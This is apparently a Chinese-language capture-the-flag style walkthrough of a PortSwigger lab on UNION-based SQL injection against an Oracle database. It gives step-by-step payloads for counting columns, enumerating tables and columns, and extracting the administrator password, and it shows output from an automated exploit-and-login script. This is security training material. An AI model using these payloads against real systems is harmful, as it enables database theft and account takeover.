# PortSwigger SQL Injection Lab 6 - Oracle 数据库内容列出与自动登录

## 1. 靶场信息

平台：PortSwigger Web Security Academy
模块：SQL Injection
关卡：SQL injection attack, listing the database contents on Oracle
难度：PRACTITIONER
目标：利用 SQL 注入获取 Oracle 数据库中的用户表名、列名、用户名和密码，并以 administrator 身份登录。

## 2. 漏洞原理

商品分类筛选参数 category 存在 SQL 注入。后台查询推测为：

SELECT ... FROM products WHERE category = '用户输入'

当前数据库是 Oracle。Oracle 的系统表查询与 MySQL/PostgreSQL 不同：

1. Oracle 的 SELECT 必须带 FROM dual。
2. 查表名可用 user_tables / all_tables。
3. 查列名可用 all_tab_columns / user_tab_columns。
4. 表名和列名在数据字典中默认大写，且本关带随机后缀。

## 3. 手工验证过程

### 第一步：判断列数

在 Burp Suite 的 Params 面板中，将 category 参数改为：

Pets' order by 2-- -

页面正常显示，说明至少有 2 列。

再改为：

Pets' order by 3-- -

页面返回 500，说明第 3 列不存在，原查询共 2 列。

### 第二步：找回显位

将 category 改为：

Pets' union select 'a','b' from dual-- -

页面回显 a 和 b，说明两列都可以回显，同时确认 Oracle 语法正确。

### 第三步：查表名

Oracle 查当前用户表名：

Pets' union select table_name,'b' from user_tables where table_name like 'USERS%'-- -

页面显示：

USERS_CGGBIE

### 第四步：查列名

查 USERS_CGGBIE 的列名：

Pets' union select column_name,'b' from all_tab_columns where table_name='USERS_CGGBIE'-- -

页面显示：

USERNAME_CYIVWS
PASSWORD_DSVSUC

### 第五步：查 administrator 密码

Pets' union select USERNAME_CYIVWS,PASSWORD_DSVSUC from USERS_CGGBIE where USERNAME_CYIVWS='administrator'-- -

页面显示：

administrator
unaqgu1gp3m2ebe9fjyv

### 第六步：登录 administrator

进入 My account，用户名 administrator，密码 unaqgu1gp3m2ebe9fjyv，登录成功后靶场右上角变绿色 Solved。

<img width="2560" height="1600" alt="lab6_web_solved" src="https://github.com/user-attachments/assets/43cd9525-595b-4b2d-95e6-b902864cbe22" />

<img width="2560" height="1600" alt="lab6_burp-admin-password" src="https://github.com/user-attachments/assets/e3a1d267-e6e2-4835-a9c7-9843593768f7" />


## 4. Python 自动化脚本验证

脚本位置：

Security-Scripts/SQLi/sqli-lab-06.py

运行命令：

python sqli-lab-06.py "https://<YOUR-LAB-ID>.web-security-academy.net" "Pets' union select USERNAME_CYIVWS,PASSWORD_DSVSUC from USERS_CGGBIE where USERNAME_CYIVWS='administrator'-- -"

终端输出：

[*] 正在查询 administrator 密码...
[*] 状态码: 200
[*] 提取到 administrator 密码: unaqgu1gp3m2ebe9fjyv
[*] 正在自动登录 administrator...
[+] 登录成功，实验已 Solved。

<img width="2560" height="1600" alt="lab6-python-login-success" src="https://github.com/user-attachments/assets/540a3431-8eec-459a-845b-c95ec98ac1cc" />


## 5. 自动登录闭环

脚本先通过 SQL 注入查询 administrator 密码，再用同一个 requests.Session()：

1. GET /login 获取 CSRF token；
2. POST /login 携带 csrf、username=administrator、password=查到的密码；
3. 检查响应是否出现 "Your username is: administrator" 或 is-solved。

## 6. 关键知识点与踩坑总结

Oracle 的 SELECT 必须带 FROM dual。
Oracle 查表名用 user_tables / all_tables，查列名用 all_tab_columns / user_tab_columns。
Oracle 表名和列名默认大写，且带随机后缀，必须实际查询，不能猜。
列名必须一字不差：本关是 USERNAME_CYIVWS，不是 USERNAME_CYIVMS，写错一个字母就 500。
UNION SELECT 列数必须和原查询一致，本关是 2 列。
当前实例分类名是 Pets'，不能套用上一关。
末尾注释符 -- 后要有空格保护，统一写 -- -。
脚本拼 URL 时 /filter 前必须有斜杠，且参数名必须是 category，不是 payload。
PowerShell 传参时不要重复传 URL，只传一个 URL 和一个 payload。
脚本只查密码不会让实验 Solved；实验 Solved 需要真正以 administrator 登录。
脚本判断不能只判断 administrator，因为题目提示区本身有该词；应判断状态码 200、排除错误页，并确认商品区出现当前密码字符串或登录后页面出现 Your username is: administrator / is-solved。
登录判断必须写 "Your username is: administrator"，少冒号或写错空格会失败。
脚本只查密码不会让实验 Solved；实验 Solved 需要真正以 administrator 登录。
脚本判断不能只判断 administrator，因为题目提示区本身有该词；应判断状态码 200、排除错误页，并确认商品区出现当前密码字符串或登录后页面出现 Your username is: administrator / is-solved。
登录判断必须写 "Your username is: administrator"，少冒号或写错空格会失败。
